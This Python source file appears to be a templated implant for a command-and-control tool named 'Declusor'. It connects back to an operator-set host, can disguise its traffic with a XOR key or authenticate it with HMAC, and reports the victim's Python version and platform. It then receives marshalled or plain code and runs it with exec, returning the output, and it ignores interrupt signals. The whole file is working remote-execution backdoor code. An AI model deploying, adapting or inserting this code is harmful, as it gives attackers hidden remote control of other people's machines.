import hashlib
import hmac
import importlib.util
import io
import json
import marshal
import os
import platform
import signal
import socket
import struct
import sys

from types import CodeType
from typing import Any, Dict, Optional, Tuple

HOST, PORT, ACK = ("$DECLUSOR_HOST", int("$DECLUSOR_PORT"), bytes.fromhex("$DECLUSOR_ACK"))
CH_EXIT = int("$DECLUSOR_CH_EXIT")
CH_STDOUT = int("$DECLUSOR_CH_STDOUT")
CH_HEARTBEAT = int("$DECLUSOR_CH_HEARTBEAT")
MAX_TLV_FRAME_SIZE = int("$DECLUSOR_MAX_TLV_FRAME_SIZE")
TRANSPORT = "$DECLUSOR_TRANSPORT"
TRANSPORT_KEY = bytes.fromhex("$DECLUSOR_TRANSPORT_KEY")
SESSION_SCOPE: Dict[str, Any] = {"__name__": "__declusor__"}


def _recv_exact(sock: socket.socket, length: int) -> Optional[bytes]:
    buf = bytearray()

    while len(buf) < length:
        chunk = sock.recv(length - len(buf))

        if not chunk:
            return None

        buf.extend(chunk)

    return bytes(buf)


class _RawChannel:
    def __init__(self, sock: socket.socket) -> None:
        self._sock = sock

    def read_exact(self, length: int) -> Optional[bytes]:
        return _recv_exact(self._sock, length)

    def write(self, data: bytes) -> None:
        if data:
            self._sock.sendall(data)

    def close(self) -> None:
        self._sock.close()


class _XorChannel:
    def __init__(self, sock: socket.socket, key: bytes) -> None:
        if not key:
            raise ValueError("XOR key cannot be empty.")

        self._sock = sock
        self._key = key
        self._read_offset = 0
        self._write_offset = 0

    def _xor(self, data: bytes, offset: int) -> bytes:
        key_len = len(self._key)
        return bytes(b ^ self._key[(offset + idx) % key_len] for idx, b in enumerate(data))

    def read_exact(self, length: int) -> Optional[bytes]:
        raw = _recv_exact(self._sock, length)
        if raw is None:
            return None

        decrypted = self._xor(raw, self._read_offset)
        self._read_offset = (self._read_offset + len(raw)) % len(self._key)
        return decrypted

    def write(self, data: bytes) -> None:
        if not data:
            return

        encrypted = self._xor(data, self._write_offset)
        self._sock.sendall(encrypted)
        self._write_offset = (self._write_offset + len(data)) % len(self._key)

    def close(self) -> None:
        self._sock.close()


class _HmacChannel:
    _HANDSHAKE_MAGIC = b"DECLHMAC1"
    _FRAME_MAGIC = b"DHMACFR1"
    _FRAME_HEADER = struct.Struct(">8sQI")
    _TAG_SIZE = 32

    def __init__(self, sock: socket.socket, key: bytes) -> None:
        if not key:
            raise ValueError("HMAC key cannot be empty.")

        self._sock = sock
        self._key = key
        self._send_counter = 0
        self._receive_counter = 0
        self._pending = bytearray()

    def _tag(self, label: bytes, *parts: bytes) -> bytes:
        digest = hmac.new(self._key, digestmod=hashlib.sha256)
        digest.update(label)
        for part in parts:
            digest.update(part)
        return digest.digest()

    def establish(self) -> None:
        hello = _recv_exact(self._sock, 10 + 32)
        if hello is None or hello[:10] != self._HANDSHAKE_MAGIC + b"I":
            raise ValueError("Invalid HMAC initiator handshake.")

        initiator_nonce = hello[10:]
        responder_nonce = os.urandom(32)
        transcript = initiator_nonce + responder_nonce
        self._sock.sendall(self._HANDSHAKE_MAGIC + b"R" + responder_nonce + self._tag(b"response", transcript))

        proof = _recv_exact(self._sock, 10 + self._TAG_SIZE)
        if proof != self._HANDSHAKE_MAGIC + b"P" + self._tag(b"proof", transcript):
            raise ValueError("HMAC initiator authentication failed.")

        self._sock.sendall(self._HANDSHAKE_MAGIC + b"A" + self._tag(b"ack", transcript))

    def read_exact(self, length: int) -> Optional[bytes]:
        while len(self._pending) < length:
            header = _recv_exact(self._sock, self._FRAME_HEADER.size)
            if header is None:
                return None

            magic, counter, payload_len = self._FRAME_HEADER.unpack(header)
            if magic != self._FRAME_MAGIC or counter != self._receive_counter:
                raise ValueError("Invalid HMAC frame header.")
            if payload_len > MAX_TLV_FRAME_SIZE:
                raise ValueError("HMAC frame payload exceeds maximum size.")

            payload = _recv_exact(self._sock, payload_len)
            received_tag = _recv_exact(self._sock, self._TAG_SIZE)
            if payload is None or received_tag is None:
                return None

            expected_tag = self._tag(b"initiator-frame", header, payload)
            if not hmac.compare_digest(received_tag, expected_tag):
                raise ValueError("HMAC frame authentication failed.")

            self._receive_counter += 1
            self._pending.extend(payload)

        result = bytes(self._pending[:length])
        del self._pending[:length]
        return result

    def write(self, data: bytes) -> None:
        if not data:
            return

        if len(data) > MAX_TLV_FRAME_SIZE:
            raise ValueError("HMAC frame payload exceeds maximum size of {} bytes.".format(MAX_TLV_FRAME_SIZE))

        header = self._FRAME_HEADER.pack(self._FRAME_MAGIC, self._send_counter, len(data))
        self._sock.sendall(header + data + self._tag(b"responder-frame", header, data))
        self._send_counter += 1

    def close(self) -> None:
        self._sock.close()


def _make_channel(sock: socket.socket) -> Any:
    if TRANSPORT == "xor":
        return _XorChannel(sock, TRANSPORT_KEY)
    if TRANSPORT == "hmac":
        chan = _HmacChannel(sock, TRANSPORT_KEY)
        chan.establish()
        return chan
    return _RawChannel(sock)


def _read_frame(chan: Any) -> Optional[Tuple[int, bytes]]:
    header = chan.read_exact(5)

    if header is None:
        return None

    channel, length = struct.unpack(">BI", header)

    if length > MAX_TLV_FRAME_SIZE:
        raise ValueError(f"TLV frame payload exceeds maximum size of {MAX_TLV_FRAME_SIZE} bytes.")

    data = chan.read_exact(length)

    if data is None:
        return None

    return channel, data


def _send_frame(chan: Any, channel: int, data: bytes) -> None:
    if len(data) > MAX_TLV_FRAME_SIZE:
        raise ValueError(f"TLV frame payload exceeds maximum size of {MAX_TLV_FRAME_SIZE} bytes.")

    chan.write(struct.pack(">BI", channel, len(data)) + data)


def _compile_or_unmarshal(payload_bytes: bytes, filename: str) -> CodeType:
    try:
        obj = marshal.loads(payload_bytes)

        if isinstance(obj, CodeType):
            return obj
    except Exception:
        pass

    source = payload_bytes.decode(errors="replace")
    return compile(source, filename, "exec")


def _execute(payload_bytes: bytes, chan: Any) -> None:
    buf = io.StringIO()
    old_out, old_err = sys.stdout, sys.stderr

    try:
        sys.stdout = sys.stderr = buf
        code = _compile_or_unmarshal(payload_bytes, "<remote>")
        exec(code, SESSION_SCOPE)
    except BaseException as exc:
        buf.write(f"[py_socket error] {type(exc).__name__}: {exc}\n")
    finally:
        sys.stdout, sys.stderr = old_out, old_err

    output = buf.getvalue().encode(errors="replace")

    if output:
        _send_frame(chan, CH_STDOUT, output)

    _send_frame(chan, CH_EXIT, b"")


def main() -> None:
    try:
        signal.signal(signal.SIGINT, signal.SIG_IGN)
    except (AttributeError, ValueError):
        pass

    existing_chan = globals().get("_chan")
    if existing_chan is not None:
        chan = existing_chan
    else:
        existing_sock = globals().get("_sock")
        if isinstance(existing_sock, socket.socket):
            sock = existing_sock
        else:
            sock = socket.create_connection((HOST, PORT))
        chan = _make_channel(sock)

    try:
        SESSION_SCOPE["_send_frame"] = lambda ch, data: _send_frame(chan, ch, data)

        metadata = json.dumps(
            {
                "version": list(sys.version_info[:3]),
                "magic": importlib.util.MAGIC_NUMBER.hex(),
                "platform": sys.platform,
                "implementation": platform.python_implementation(),
            }
        ).encode("utf-8")

        _send_frame(chan, CH_STDOUT, metadata)

        libraries_frame = _read_frame(chan)

        if libraries_frame is not None:
            _, libraries_bytes = libraries_frame

            try:
                libraries_code = _compile_or_unmarshal(libraries_bytes, "<libraries>")
                exec(libraries_code, SESSION_SCOPE)
            except (Exception, SystemExit) as exc:
                err_msg = f"[py_socket library error] {type(exc).__name__}: {exc}\n"
                sys.stderr.write(err_msg)

        chan.write(ACK)

        while True:
            frame = _read_frame(chan)
            if frame is None:
                break

            channel, payload_bytes = frame

            if channel == CH_HEARTBEAT:
                _send_frame(chan, CH_HEARTBEAT, b"")
                continue

            _execute(payload_bytes, chan)
    finally:
        chan.close()


if __name__ == "__main__" or "_chan" in globals() or "_sock" in globals():
    main()
